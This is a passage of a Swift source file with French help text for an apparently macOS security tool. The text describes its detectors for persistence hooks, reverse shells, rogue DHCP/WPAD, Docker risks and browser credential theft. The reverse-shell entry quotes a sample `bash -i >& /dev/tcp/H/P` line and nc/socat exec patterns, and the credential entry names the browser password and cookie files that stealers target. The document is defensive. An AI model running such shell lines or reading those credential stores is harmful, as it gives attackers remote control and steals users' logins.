partage un worktree lié), et un dossier partagé n'est surveillé qu'une fois ; les copies de travail au-delà de la 400e ne sont pas surveillées, et `get_guard_status` affiche alors persistenceMonitor en partial avec `scopeLimited` à true dans ses readers), hooks d'ouverture et de fermeture de session (LoginHook / LogoutHook dans `/Library/Preferences/com.apple.loginwindow.plist`) et scripts d'action de dossier (`~/Library/Scripts/Folder Action Scripts` et `/Library/Scripts/Folder Action Scripts` ; l'AppleScript compilé est lu avec osadecompile, les bundles `.scptd` ne sont pas lus). Vérification toutes les 5 secondes ; le premier passage enregistre seulement l'existant et ne signale rien. `emond` n'est pas couvert.
                • Fichiers de démarrage de Python : les fichiers que Python exécute lui-même à chaque démarrage sont aussi surveillés. Ce sont les fichiers `.pth`, `sitecustomize.py` et `usercustomize.py` des dossiers site de Python et des environnements virtuels sous le dossier personnel (recherchés sur quatre niveaux et de nouveau chaque minute ; Desktop, Documents, Downloads et Library sont ignorés), ainsi que le module qu'un fichier `.pth` importe depuis son propre dossier. Seul le code qui lit trois types de magasins d'identifiants ou plus, décode des données et les exécute directement, télécharge du contenu et l'exécute directement, ou a la forme d'un reverse shell est signalé ; un module qui cache ses chaînes n'est pas vu.
                • Jugement (les endroits ci-dessus) : seule une ligne qui a la forme d'un reverse shell, d'un décodage suivi d'une exécution, d'un téléchargement suivi d'une exécution ou de l'exécution d'un programme situé dans un dossier temporaire (`/tmp`, `/var/folders`, etc.) est signalée. Une nouvelle ligne ordinaire ne l'est pas. Les fichiers de démarrage du shell, `~/.ssh/rc` et les hooks git sont modifiés en permanence par leur propriétaire : une ligne suspecte déjà présente n'est donc pas signalée de nouveau, seule une ligne nouvelle l'est. Un hook de session est signalé du seul fait d'être défini.
                • Par défaut : activé par défaut avec Pro. Basculez sous Protection contre les malwares → « Surveiller les nouveaux enregistrements de démarrage automatique (LaunchAgent/Daemon) (Pro) ».
                """,
                recommendation: "Si vous recevez une alerte d'enregistrement inconnu, examinez le plist affiché dans la notification et supprimez-le si vous ne le reconnaissez pas. Juste après l'installation d'une app légitime, c'est généralement sans danger. Pour une alerte concernant un fichier de démarrage ou similaire, vérifiez la ligne indiquée dans la notification et supprimez-la si vous ne la reconnaissez pas."
            ),
            LocalizedEntry(
                id: "feat_web_worker_crash_guard",
                title: "Surveiller les plantages des workers du serveur web (Pro)",
                summary: "Vous notifie lorsque des workers nginx, Apache ou PHP-FPM plantent de façon répétée en peu de temps. Le processus maître recrée chaque worker : aucune autre surveillance ne le voit.",
                details: """
                • Surveillé : les journaux d'erreurs de nginx, d'Apache et de PHP-FPM (Homebrew et celui intégré à macOS) et tout `error_log` nommé dans la configuration de nginx ou de PHP-FPM. Toutes les 5 secondes, seules les lignes ajoutées depuis la dernière lecture sont lues.
                • Jugement : trois arrêts en cinq minutes sur un signal de plantage (SIGSEGV, SIGABRT, SIGBUS, SIGILL, SIGFPE). SIGKILL et assimilés ne comptent pas.
                • Notification seule : une fois par serveur et par heure ; rien n'est arrêté ni bloqué.
                • Par défaut : activé avec Pro.
                • État : il n’y a pas d’interrupteur ; la surveillance démarre avec l’app. Le nombre de journaux suivis figure dans la fenêtre « Réglages des règles de web shells… » du menu. Sans journal à suivre (un Mac sans serveur web, par exemple), rien n’est surveillé et webWorkerCrashWatch dans `get_guard_status` est off (raison log_not_found). La notification est réservée à Pro.
                • Rotation des journaux : quand un journal est remplacé par un autre fichier, raccourci, ou vidé sur place puis réécrit (copytruncate), le nouveau contenu est lu depuis le début. Même s'il a de nouveau dépassé l'ancienne position après un copytruncate, un hachage de ses 256 premiers octets le distingue.
                """,
                recommendation: "Consultez le journal d'erreurs avec `grep signal`, puis cherchez dans le journal d'accès, aux mêmes heures, les requêtes juste avant chaque plantage. Vérifiez aussi qu'aucun correctif de sécurité de nginx ou d'Apache n'est en attente."
            ),
            LocalizedEntry(
                id: "feat_docker_event_guard",
                title: "Détecter les conteneurs Docker privilégiés et les montages docker.sock (Pro, désactivé par défaut)",
                summary: "Vous avertit, au démarrage d'un conteneur, des configurations Docker risquées pouvant mener à une évasion de conteneur, comme des conteneurs démarrés avec `--privileged` ou avec `/var/run/docker.sock` monté.",
                details: """
                • Fonctionnement : toutes les 20 secondes, `docker ps` repère uniquement les conteneurs nouvellement démarrés, et `docker inspect` vérifie leurs paramètres. Le format de détection est identique à celui de l'édition Linux, de sorte que les deux plateformes signalent les mêmes conditions.
                • Notification uniquement : il s'agit d'une configuration risquée, non d'une compromission confirmée (un agent de surveillance peut être exécuté en mode privilégié à dessein), donc rien n'est bloqué automatiquement.
                • Désactivé par défaut : la plupart des utilisateurs n'utilisent pas Docker, donc cette fonction est désactivée même en Pro.
                • Test : « ⚠️ Simulation de détection des risques Docker (Test)… » vérifie le chemin de notification sans toucher à Docker.
                • Conteneurs Exegol (environnement de pentest) : lorsqu'un conteneur signalé pour le mode privilégié ou autre porte des étiquettes `org.exegol.*` ou utilise une image officielle Exegol (`registry.exegol.com/exegol`, `nwodtuhs/exegol`), la notification ajoute une ligne qui le précise. Être un conteneur Exegol ne déclenche jamais une notification à lui seul (beaucoup le démarrent volontairement).
                • Ce qu’elle ne voit pas : les conteneurs déjà en cours à l’activation ne sont pas inspectés. La vérification a lieu toutes les 20 secondes : un conteneur qui démarre et s’arrête entre deux passages n’est pas vu. Tant que docker ne répond pas (Docker Desktop arrêté ou non installé), rien ne peut être détecté, et l’élément de menu reçoit ⚠️ et la raison.
                """,
                recommendation: "Si vous utilisez Docker pour le développement, activez cette fonction pour repérer tôt les risques d'évasion de conteneur."
            ),
            LocalizedEntry(
                id: "feat_reverse_shell_watch",
                title: "Détection en direct des reverse shells (Pro)",
                summary: "Vérifie toutes les quelques secondes si l'entrée et la sortie d'un shell ou d'un interpréteur de l'utilisateur connecté forment une connexion TCP sortante vers un serveur externe, et signale tout reverse shell suspecté. Réservé à Pro, activé par défaut.",
                details: """
                • Ouverture : activez ou désactivez via l'élément de la barre des menus « 🐚/✅ Surveiller en continu les reverse shells (Pro) ».
                • Fonctionnement : toutes les 4 secondes, il lit avec libproc la liste des processus et les descripteurs de fichiers ouverts par chacun. Aucune commande externe comme lsof n'est lancée et le contenu de la connexion n'est jamais lu. Lorsque l'extension réseau de RoamSwitch est installée, le processus qui détient une connexion TCP sortante est aussi examiné immédiatement, dès que l'extension voit la connexion. L'examen toutes les 4 secondes continue comme avant, avec ou sans l'extension.
                • Formes détectées : (1) un shell ou un interpréteur (sh, bash, zsh, python, perl, ruby, php, node, etc.) dont l'entrée (fd 0) et la sortie (fd 1) sont la même connexion TCP sortante établie (`bash -i >& /dev/tcp/H/P 0>&1`, ou une ligne Python qui reprend un socket par dup2). (2) nc, ncat ou socat qui relie un programme à la connexion avec `-e`, `--exec` ou `exec:`. (3) un nc à côté d'un shell lancé par le même parent, dont l'entrée et la sortie sont des tubes (la boucle `mkfifo` ; le nc livré avec le Mac n'a pas de `-e`, c'est donc la forme utilisée).
                • Pairs surveillés : adresses publiques par défaut. Le réseau local domestique, Tailscale (100.64.0.0/10) et les conteneurs ne sont pas surveillés, pour que le développement à distance et ProxyCommand ne déclenchent pas de fausse alerte. L'élément de menu « Détection de reverse shell : inclure les pairs du réseau local » (ou `defaults write com.tetsuharu.RoamSwitch RoamSwitch.ReverseShellWatch.IncludePrivateV1 -bool true`) les ajoute ; la boucle locale n'est jamais surveillée.
                • Ce qui compte comme sortant : une connexion acceptée sur un port d'écoute, ou dont le port local est inférieur à 49152, n'est pas considérée comme un reverse shell.
                • Quand il notifie : seulement si le même état est vu dans deux analyses consécutives, une fois par processus. Un même nom de programme vers un même pair est signalé au plus une fois toutes les 15 minutes.
                • Notification seule : il ne termine jamais le processus et ne coupe jamais le réseau de lui-même.
                • Limites : l'app lit les processus de l'utilisateur connecté et l'assistant root lit ceux des autres comptes, root compris. Un assistant plus ancien que l'app n'est pas interrogé : un processus root n'est alors pas visible. Les programmes dont le nom n'est pas dans la liste ne sont pas surveillés, ni les connexions vers des adresses privées tant que cet élément de menu est désactivé. Un reverse shell seulement écrit dans un fichier de script n'est visible qu'une fois connecté.
                • Liste d'autorisation : pour un programme que vous reconnaissez, utilisez « Ajouter la dernière détection de reverse shell à la liste d'autorisation… » pour l'ajouter sous la forme « nom@destination ».
                • La règle `exec.reverse_shell_argv` de l'enregistreur d'exécution des processus (feat_exec_recorder) détecte au démarrage la forme écrite dans une ligne de commande. Cette fonction détecte l'état réel une fois la connexion établie.
                • Désactivé automatiquement si la licence Pro est perdue.
                """,
                recommendation: "Quand une notification apparaît, vérifiez le chemin du programme et son processus parent. Si vous ne le reconnaissez pas, terminez le processus et coupez le réseau avant d'enquêter."
            ),
            LocalizedEntry(
                id: "feat_network_settings_watch",
                title: "Surveillance des changements de réglages réseau (faux DHCP et WPAD, Pro)",
                summary: "Compare les serveurs DNS, le routeur et la configuration automatique du proxy (PAC) distribués par le réseau connecté avec ce que le même réseau avait donné auparavant, et signale toute différence. C'est un indice de faux serveur DHCP ou d'attaque de l'homme du milieu par WPAD. Réservé à Pro, activé par défaut.",
                details: """
                • Ouverture : activez ou désactivez via l'élément de la barre des menus « 🌐/✅ Surveiller les changements de réglages réseau (Pro) ».
                • Fonctionnement : il reçoit les changements du magasin de configuration système de macOS (SCDynamicStore), attend quelques secondes, puis lit le DNS et le routeur des interfaces filaire et Wi-Fi (en). Aucune commande externe ni communication réseau n'est utilisée.
                • Avec quoi il compare : un réseau se reconnaît à son nom Wi-Fi (SSID), ou à l'adresse matérielle du routeur quand le nom est illisible et en filaire. Un réseau vu pour la première fois est seulement mémorisé, sans notification.
                • Changements signalés : (1) un serveur DNS jamais vu sur ce réseau (l'adresse du routeur lui-même, les résolveurs publics connus et le DNS sécurisé de RoamSwitch sont exclus). (2) un routeur jamais vu et un serveur DNS jamais vu qui apparaissent ensemble : c'est ce que distribue un faux serveur DHCP, et la notification conseille de ne plus utiliser ce réseau si vous ne reconnaissez pas le changement. (3) une configuration automatique du proxy (PAC) provenant d'un hôte jamais vu. (4) la « détection automatique du proxy » (WPAD) nouvellement activée. Si le routeur lui-même est nouveau et distribue en plus sa propre adresse comme serveur DNS, la même notification s'affiche (nouveau routeur et nouveau serveur DNS) ; l'adresse du routeur n'est exclue que lorsque le routeur est déjà connu.
                • Ce qu'il ignore : un routeur qui change seul est seulement mémorisé (le remplacement est courant, et les changements de passerelle relèvent de l'historique réseau et de la surveillance ARP). Les VPN, Tailscale et autres tunnels (utun, etc.) ne sont pas lus. Un DNS enregistré dans les réglages d'un service (par vous, un profil de configuration ou le DNS sécurisé de RoamSwitch) ne vient pas du réseau et n'est pas comparé à l'historique du réseau (le point suivant s'en charge). Un profil DNS-over-HTTPS n'apparaît pas ici. Sur un réseau qui a montré trois routeurs ou plus (campus ou bureau avec un sous-réseau par site), un nouveau routeur est considéré comme normal.
                • DNS enregistré : un serveur DNS nouveau dans les réglages enregistrés d'un service filaire ou Wi-Fi (écrit par `networksetup -setdnsservers` ou par le panneau Réseau des Réglages Système) est signalé une fois, comme avertissement faible. L'adresse du routeur lui-même, la boucle locale, les résolveurs publics connus, le DNS sécurisé de RoamSwitch et tout ce que ce service avait déjà enregistré sont exclus. On ne peut pas savoir qui a écrit le réglage enregistré, donc un changement fait par vous se présente de la même façon ; acceptez-le depuis le menu pour l'enregistrer comme connu. Le premier relevé après le démarrage de la surveillance et un service vu pour la première fois sont seulement appris. Les services de tunnels (utun, etc.) ne sont pas lus.
                • Acceptation : la même notification n'est envoyée qu'une fois. Pour un changement dont vous connaissez la raison, comme le remplacement du routeur, choisissez dans le menu « Mettre à jour la référence des réglages réseau avec l'état actuel… » pour enregistrer l'état présent comme celui de ce réseau. Il n'accepte jamais de lui-même.
                • Lien avec l'audit : l'élément d'audit « Détection automatique du proxy (WPAD / PAC) » (proxy_autodiscovery) vérifie si WPAD ou un PAC fourni par le réseau est en vigueur à l'instant.
                • Notification seule : il ne modifie aucun réglage et ne bloque rien.
                • Limites : un faux serveur DHCP n'est pas visible en lui-même ; seule la différence de son résultat est un indice. Un faux serveur qui distribue les mêmes DNS et routeur qu'avant n'est pas trouvé. macOS n'a pas de LLMNR. Le service de noms NetBIOS (netbiosd) existe sur macOS, mais la falsification de ses réponses n'est pas surveillée. mDNS (Bonjour) est une fonction qui marche comme prévu et n'est pas traitée comme un constat.
                • Désactivé automatiquement si la licence Pro est perdue.
                """,
                recommendation: "Quand une notification apparaît, vérifiez le nom du réseau et les serveurs DNS ou le routeur indiqués. Si vous avez changé de routeur ou de fournisseur, acceptez ; si vous ne reconnaissez pas, cessez d'utiliser ce réseau."
            ),
            LocalizedEntry(
                id: "feat_browser_credential_watch",
                title: "Surveillance de l'accès aux identifiants du navigateur (Pro, désactivée par défaut)",
                summary: "Vous avertit lorsqu'un programme autre que le navigateur lit le fichier où un navigateur garde ses mots de passe ou ses cookies enregistrés. Réservée à Pro, désactivée par défaut, notification seule. Les programmes que vous reconnaissez, comme un programme de sauvegarde, peuvent être exceptés.",
                details: """
                • Accès : élément de menu « Surveillance de l'accès aux identifiants du navigateur (Pro) ». Elle est désactivée par défaut, même avec Pro. Elle apprend qui a ouvert le fichier par l'extension Endpoint Security ; sans l'extension, elle surveille elle-même les fichiers et cherche ensuite le programme avec lsof, ce qui peut ne pas permettre de le nommer.
                • Ce qu'elle surveille : les fichiers de mots de passe et de cookies enregistrés de Chrome, Brave, Edge, Vivaldi, Chromium, Arc, Opera et Opera GX (Login Data, Cookies), de Firefox (logins.json, key4.db, cookies.sqlite), et Cookies.binarycookies de Safari seulement lorsque macOS laisse RoamSwitch lire ce dossier. Une lecture par le navigateur lui-même n'est pas signalée.
                • La notification : nomme le magasin, le programme (chemin complet et PID), son parent et sa commande. Une lecture par un programme inconnu peut venir d'un logiciel malveillant qui vole des identifiants (MITRE T1539). Notification seule : le réseau n'est jamais coupé.
                • Exceptions (Pro) : un programme de sauvegarde comme rsync, restic ou Carbon Copy Cloner lit ces fichiers par conception. Utilisez le bouton de la notification, ou saisissez une entrée dans l'élément de menu « Notifications d'identifiants de navigateur arrêtées… ». Une entrée est un ID d'équipe de signature (tous les programmes de ce développeur ; la signature doit être valide) ou un chemin de programme (exactement ce chemin ; un autre fichier placé plus tard au même chemin est aussi concerné, car un chemin ne porte pas de signature). Une entrée n'expire pas ; la liste compte 64 entrées au plus, et les boutons des notifications peuvent servir 20 fois par jour. « Reprendre toutes les notifications arrêtées » dans la fenêtre vide la liste.
                • Pas de bouton pour les outils généraux : la notification d'un shell, d'un interpréteur ou d'un outil réseau comme sh, python ou curl n'a pas de bouton, car l'excepter masquerait tous les scripts exécutés par son intermédiaire. Une telle entrée ne peut être ajoutée qu'en la saisissant dans la fenêtre.
                • Ce que fait un accès excepté : ni bannière ni entrée dans l'historique des notifications. Il est consigné comme information (« excepté par la personne ») dans le journal d'activité de sécurité (`get_incident_timeline`, source browserCredentialWatch) et n'apparaît pas dans `recentEvents` de `get_browser_credential_watch_status`. La surveillance reste active et compte comme telle.
                • MCP : l'entrée `browserCredentialWatchGuard` de `get_guard_status` contient `userExclusionCount` et `userExclusions` (kind, value, developerName, addedAt, source), en lecture seule. Aucune exception ne peut être ajoutée par MCP. `source` indique comment l'entrée a été ajoutée (bouton de la notification ou saisie manuelle) ; les entrées d'une version antérieure n'en ont pas.
                """,
                recommendation: "Si vous n'avez pas installé le programme vous-même, prenez la notification au sérieux : trouvez d'où vient le programme, terminez-le et changez les mots de passe enregistrés dans ce navigateur. N'exceptez que des programmes installés volontairement, comme un outil de sauvegarde."
            ),
        ]
    }

    // MARK: - Features: audit, monitoring & platform

    private static func featuresFrAudit() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "feat_critical_path_fim",
                title: "Surveillance de l'altération des fichiers système critiques (Critical Path FIM) (Pro)",
                summary: "Enregistre une référence SHA-256 de fichiers critiques comme sudoers, la configuration SSH, PAM et hosts, que les mises à jour légitimes du système ou les installations d'apps ne modifient presque jamais, et vous avertit de toute modification, suppression ou nouveau fichier.",
                details: """
                • Fichiers : `/etc/sudoers`, tout ce qui se trouve sous `/etc/sudoers.d/`, tout ce qui se trouve sous `/etc/pam.d/`, `/etc/ssh/sshd_config`, tout ce qui se trouve sous `/etc/ssh/sshd_config.d/`, `/etc/hosts`, ainsi que `~/.ssh/authorized_keys` de root. Ils sont réservés à root, donc l'assistant privilégié calcule les empreintes.
                • Quand : les FSEvents sur `/etc`, `/etc/pam.d` et `/etc/ssh` déclenchent une nouvelle analyse quasi instantanée, avec une analyse horaire en filet de sécurité.
                • Référence : capturée lors de la première analyse. Une modification ou une suppression détectée n'est jamais adoptée automatiquement comme nouvelle référence : le constat persiste jusqu'à ce qu'une personne l'examine ; le même état n'est pas renotifié, toute nouvelle modification l'est. Un fichier ajouté ou supprimé sous `/etc/ssh/sshd_config.d/` est notifié une fois puis pris en compte dans la référence. sudoers, sudoers.d, PAM (`/etc/pam.d/`) et le authorized_keys de root sont des détections protégées : rien n'y est intégré automatiquement, ajouts et suppressions compris, et ni le filtre des notifications répétées ni une fenêtre de maintenance ne retiennent leurs alertes (feat_automation_safety). `/etc/pam.d/sudo_local`, créé quand Touch ID est activé pour sudo, est notifié une fois et reste un constat jusqu'à ce qu'il soit accepté. Quand un fichier PAM change après une mise à jour de macOS, l'alerte le précise. Pour les accepter : Protection contre les malwares → « Mettre à jour la référence des fichiers critiques à l'état actuel… », qui affiche d'abord la liste des différences.
                • Avertissement d'angle mort : si l'assistant reste inaccessible pendant 3 analyses consécutives, vous êtes averti que la détection d'altération ne fonctionne pas.
                • Remarque : pendant que la Protection des liens fonctionne en solution de repli hosts, RoamSwitch peut lui-même réécrire sa section gérée de `/etc/hosts`. Les LaunchAgents / Daemons sont couverts par feat_persistence_monitor_guard.
                • Par défaut : activé automatiquement lors de la première activation de Pro. Menu : Protection contre les malwares → « Surveiller périodiquement les fichiers système critiques contre toute altération (Pro) ».
                • Indice SSH : la notification ajoute les sessions SSH ouvertes sur la même période (à partir de 30 minutes avant la modification) : source, compte, méthode d'authentification et si la session est toujours ouverte. Ce n'est qu'un indice fondé sur la coïncidence des horaires ; il ne dit pas si cette session a modifié le fichier (ce Mac n'enregistre pas quel processus y a écrit). Si aucune connexion SSH n'a été trouvée, elle l'indique.
                """,
                recommendation: "En cas d'alerte, vérifiez si vous avez vous-même effectué le changement (par exemple `sudo visudo` ou une modification de configuration). Sinon, examinez immédiatement le fichier et envisagez de changer votre mot de passe."
            ),
            LocalizedEntry(
                id: "feat_security_log_audit",
                title: "Audit des journaux de sécurité Mac (manuel, détection d'anomalies de modèle, copie pour consultation IA)",
                summary: "Extrait des journaux unifiés de macOS les échecs sudo, les connexions SSH, les blocages Gatekeeper, les détections XProtect et les événements d'authentification, et liste aussi les nouveaux motifs de journal et les pics de fréquence (anomalies de modèle). Disponible dans l'édition gratuite.",
                details: """
                • Ouvrir : Audit de sécurité Mac → « 📜 Audit des journaux de sécurité Mac… », ou l'outil MCP `audit_security_logs`.
                • Période : dernières 24 heures, 3 jours ou 7 jours.
                • Cartes récapitulatives : échecs Sudo, connexions SSH, blocages Gatekeeper, détections XProtect, anomalies de modèle. Filtrable par catégorie et interrogeable.
                • Anomalies de modèle : les lignes de journal sont transformées en modèles en masquant les parties variables (adresses IP, adresses hexadécimales, nombres). Cela fait ressortir les motifs jamais vus sur ce Mac ([nouveau]) et les pics bien au-dessus de leur fréquence habituelle ([pic z=…], score z de 3 ou plus). La fréquence de chaque motif est apprise après 3 observations, après quoi un volume normal ne déclenche plus d'alerte.
                • Verdict en langage clair : un assistant à base de règles sur l'appareil résume le résultat pour les non-experts avec des points précis à vérifier (aucune API externe).
                • Sortie : « Copier le rapport », « Copier les éléments pour consultation IA » (copie une question plus les journaux à coller dans Claude, ChatGPT et similaires ; RoamSwitch n'envoie rien), et « Exporter CSV (Pro) ».
                """,
                recommendation: "Exécutez cet audit lorsque des notifications suspectes se poursuivent ou que le Mac se comporte étrangement, et vérifiez les détections XProtect ou une hausse des échecs sudo."
            ),
            LocalizedEntry(
                id: "feat_scheduled_log_audit",
                title: "Audit périodique des journaux (Pro)",
                summary: "Lance l'audit des journaux en arrière-plan toutes les heures. Il ne notifie que les lignes dont le type et la marche à suivre sont clairs, comme les échecs d'authentification et les changements d'autorisations. Les anomalies purement statistiques dont le type est indéterminé ne sont pas notifiées ; elles sont enregistrées dans l'historique des notifications.",
                details: """
                • Calendrier : toutes les heures, sur la dernière heure. La première analyse a lieu environ 10 secondes après l'activation ; comme elle contient les journaux de démarrage de l'app, elle apprend seulement et ne notifie jamais.
                • Types notifiés : refus de sudo (mauvais mot de passe, etc.), échecs et réussites de connexion SSH, échecs d'authentification administrateur, réinitialisations d'autorisations de confidentialité, blocages de Gatekeeper, avertissements du noyau (panic, watchdog), erreurs de disque et de système de fichiers, et plantages répétés d'une app (3 fois ou plus dans une analyse). La gravité est fixée par type et ne dépend pas de la taille d'une statistique.
                • Notification : la conclusion, l'action et la cause, puis le programme et sa signature, la première occurrence, la fréquence passée de ce type et la commande `log show` qui affiche les lignes.
                • Seulement dans l'historique des notifications : les exécutions avec les droits d'administrateur (par exemple une authentification administrateur réussie). Les nouveaux motifs et pics de fréquence dont le type est indéterminé sont enregistrés en un seul élément, « Audit des journaux : nouveaux motifs non classés : N », sans notification.
                • Partagé avec l'audit manuel : utilise la même analyse et la même base apprise que « Audit des journaux de sécurité Mac » (manuel) et l'outil MCP `audit_security_logs`. Tant que l'audit périodique des journaux fonctionne (activé, avec Pro actif), un audit par MCP se limite à examiner et à répondre : il ne modifie ni la base apprise ni l'historique des notifications. L'audit périodique suivant vous signale donc quand même ce que MCP a trouvé en premier.
                • Par défaut : activé automatiquement à la première activation de Pro. Menu : Protection contre les malwares → « Audit périodique des journaux (Pro) ».
                """,
                recommendation: "Quand une notification arrive, collez la commande de sa ligne « Vérifier » dans le Terminal pour voir les lignes. Si c'était votre action (votre sudo, votre échec de connexion), rien à faire."
            ),
            LocalizedEntry(
                id: "feat_containment_incident_timeline",
                title: "Chronologie des incidents de confinement (registre unifié, correspondance MITRE ATT&CK)",
                summary: "Enregistre les quatre réponses automatiques (usurpation ARP, fichiers leurres de rançongiciel, coupure liée à XProtect, blocage automatique de port inconnu) dans un registre chronologique unique sur l'appareil, afin que vous puissiez revoir plus tard ce qui s'est passé, ce qui a été fait et quand cela a été résolu.",
                details: """
                • Enregistré : heure, source, gravité, résumé, nom du processus et PID (si connu), action entreprise, ainsi que l'heure et la raison de la résolution (levé manuellement, levé automatiquement après délai, ou ajouté à la liste d'autorisation).
                • MITRE ATT&CK : un identifiant de technique n'est ajouté que lorsque la correspondance est certaine (usurpation ARP = T1557 ; fichier leurre supprimé ou renommé = T1485 ; chiffrement = T1486 ; autre altération = T1565). Rien n'est deviné.
                • Stockage : `~/Library/Application Support/RoamSwitch/containment_incident_timeline.json` (les 200 plus récents). Jamais envoyé nulle part.
                • L'outil MCP `get_incident_timeline` renvoie cette chronologie unifiée (utile pour un tri avec une IA locale pendant un Air-Gap). L'historique par protection est également disponible via `get_canary_status`, `get_port_anomaly_incidents` et `get_runtime_threat_status`.
                • Quand un lot de preuves est enregistré, l'enregistrement s'ajoute comme entrée sous celle de la détection, et l'entrée de la détection reçoit le nom du lot et le SHA-256 de son manifeste. Le lien n'est fait que si l'identifiant de l'entrée déclencheuse est connu, jamais sur la seule proximité dans le temps. `get_incident_timeline` ajoute parentEventID, rootEventID et evidenceRefs seulement là où ils existent. `get_incident_timeline` vérifie aussi chaque lot nommé par evidenceRefs par rapport à la chaîne d'ancrage telle qu'elle est maintenant et renvoie le résultat dans evidenceChecks (matches, bundle_missing, manifest_altered, ref_changed, chain_broken, not_anchored, unchecked) ; stale vaut true quand la référence ne correspond plus à la chaîne.
                • Quand le fichier d’enregistrement est illisible (endommagé ou sans permission), il est signalé comme illisible au lieu d’une liste vide (fenêtre du journal d’activité ; recordFile vaut unreadable dans `get_incident_timeline`). Un fichier endommagé est mis de côté en .bak avant l’écriture du prochain enregistrement (ni écrasé ni supprimé).
                • Chaîne des entrées : chaque entrée porte le hachage de la précédente (prevHash, SHA-256). Si une partie des entrées a été modifiée ou supprimée et que la chaîne ne se vérifie pas, la fenêtre du journal d'activité affiche un bandeau, et `get_incident_timeline` le signale dans chain et chainBreak. Ce n'est qu'un avertissement : toutes les entrées lisibles restent affichées. Il n'y a pas de clé, donc une réécriture du fichier entier n'est pas distinguée.
                • Entrée perdue : quand l'entrée du gardien qui a créé l'enregistrement a été perdue entre 5 minutes avant et 1 minute après (ou l'est maintenant), l'enregistrement reçoit blindNear, et le journal d'activité indique que des événements liés ont pu passer inaperçus.
                • Regroupement : en plus des processus reliés à la même cause par le programme qui les a lancés et du même processus, les incidents de `get_incident_timeline` regroupent aussi les entrées sur la même adresse distante (source SSH, source d'un balayage de ports, pair d'un reverse shell ; dans les 60 minutes) et celles d'une même session SSH (sshSession). Le regroupement est une estimation automatique, pas la preuve d'une seule attaque.
                """,
                recommendation: "Après une coupure automatique, consultez cette chronologie avec l'historique des notifications pour trouver la cause et éviter une récidive."
            ),
            LocalizedEntry(
                id: "feat_automation_safety",
                title: "Détections protégées, fenêtre de maintenance, et enregistrement et limites des réponses automatiques",
                summary: "Les détections qui demandent toujours une personne (détections protégées) sont définies à un seul endroit, et leurs alertes ne sont jamais retenues. Chaque blocage, mise en pause et isolement automatique est enregistré et confirmé sur l'état réel ; ce qui dépasse l'étendue fixée des réponses automatiques n'est plus qu'une recommandation.",
                details: """
                • Détections protégées : la lecture d'un identifiant leurre (honeytoken), et les modifications de sudoers et sudoers.d, de PAM (`/etc/pam.d/`) et du authorized_keys de root. Elles échappent au filtre des notifications répétées, à la fenêtre de maintenance et à toute adoption automatique dans une référence. Une modification de PAM après une mise à jour de macOS n'est pas non plus intégrée automatiquement ; l'alerte indique qu'elle a été trouvée après la mise à jour. Seul « Mettre à jour la référence des fichiers critiques à l'état actuel… » les intègre à la référence.
                • Fenêtre de maintenance : menu → « Récupération et désinstallation » → « Démarrer une fenêtre de maintenance… ». Choisissez 1, 2 ou 4 heures ; un motif est obligatoire. Le mot de passe d'un administrateur est nécessaire, et l'assistant privilégié l'enregistre avec les droits root. Pendant ce temps, les notifications autres que les détections protégées sont conservées dans l'historique des notifications sans bannière ni son, et un résumé est affiché une fois à la fin. La détection et les réponses automatiques continuent.
                • Enregistrement des réponses automatiques : le blocage d'une source SSH, le blocage d'une source de balayage de ports, l'Air-Gap, la mise en pause d'un processus et le verrouillage d'un compte de serveur web sont enregistrés par l'assistant privilégié avant et après leur exécution (`/Library/Application Support/RoamSwitch/action_journal.jsonl`, lisible et modifiable par root seulement). Après chacune, les règles pf (`pfctl -sr`) ou l'état du processus sont relus, et elle n'est marquée faite que si elle est effective. Si l'assistant a redémarré entre-temps, l'enregistrement est clos au démarrage d'après l'état réel. Les fichiers mis en quarantaine sont enregistrés par l'app dans son propre enregistrement.
                • Restauration d'urgence du réseau : les réponses réseau enregistrées (Air-Gap, blocages de sources SSH, blocages de sources de balayage) sont d'abord annulées de la plus récente à la plus ancienne, puis les éléments habituels sont réinitialisés. Les processus en pause et les comptes verrouillés se libèrent depuis leurs propres écrans.
                • Limites des réponses automatiques : menu → « Récupération et désinstallation » → « Limites des réponses automatiques… ». Réglez jusqu'où les réponses automatiques peuvent aller (rien / jusqu'au blocage d'une source / jusqu'à la mise en pause d'un processus / jusqu'à l'Air-Gap). Au-delà, rien n'est fait et « Une réponse automatique est devenue une recommandation » est notifié (une fois par heure et par type). Les réponses faites à la main ne sont pas limitées. Les modifier demande le mot de passe d'un administrateur.
                • Rien de tout cela ne peut être modifié depuis un agent IA (MCP).
                """,
                recommendation: "Si vous savez que des travaux ou une mise à jour vont provoquer beaucoup de notifications, utilisez une fenêtre de maintenance, puis consultez le résumé et l'historique des notifications."
            ),
            LocalizedEntry(
                id: "feat_forensic_evidence_bundles",
                title: "Lots de preuves d'incident et détection des altérations",
                summary: "Les lots de preuves enregistrés automatiquement lors du confinement d'un ransomware ou d'une menace à l'exécution sont vérifiés ensuite, grâce à un enregistrement en chaîne conservé hors des lots, pour savoir s'ils ont été modifiés. C'est de la détection d'altération, pas de la prévention.",
                details: """
                • Enregistrement : lors du confinement d'un ransomware ou d'une menace à l'exécution, la liste des processus, les connexions réseau, les fichiers récemment modifiés dans les dossiers surveillés et (si on l'a identifié) les fichiers ouverts du processus suspect sont enregistrés sous forme de lot dans `~/Library/Application Support/RoamSwitch/incident-evidence/`. manifest.json contient le SHA-256 de chaque fichier. Une capture de paquets et la mémoire du processus n'en font pas partie. Les adresses, ports et états des sockets TCP et UDP du processus suspect sont aussi enregistrés (`process/network.json` ; pas ce qui a été envoyé). Exception : si vous activez l'option « Pré-capture de paquets » (désactivée par défaut, Pro), le trafic des dernières secondes est enregistré, chaque paquet étant coupé à la fin de ses en-têtes (sans contenu ; `packet_preroll/`, avec le SHA-256 de chaque fichier). La capture elle-même écrit les 96 premiers octets de chaque paquet (les en-têtes et, s'ils sont courts, un peu du contenu) dans un dossier que seul root peut lire, pour une courte durée récente seulement.
                • Lien : manifest.json contient l'identifiant de l'entrée de détection qui a déclenché l'enregistrement (seulement s'il est connu). Dans la chronologie des incidents, l'entrée de détection renvoie à ce lot par son nom.
                • Chaîne : le SHA-256 du manifeste du lot est écrit, ligne par ligne et avec le hachage de la ligne précédente, dans `chain.log` en dehors du lot (dans le même dossier incident-evidence, 0600). Une écriture n'est validée qu'après avoir été vidée sur le disque (F_FULLFSYNC).
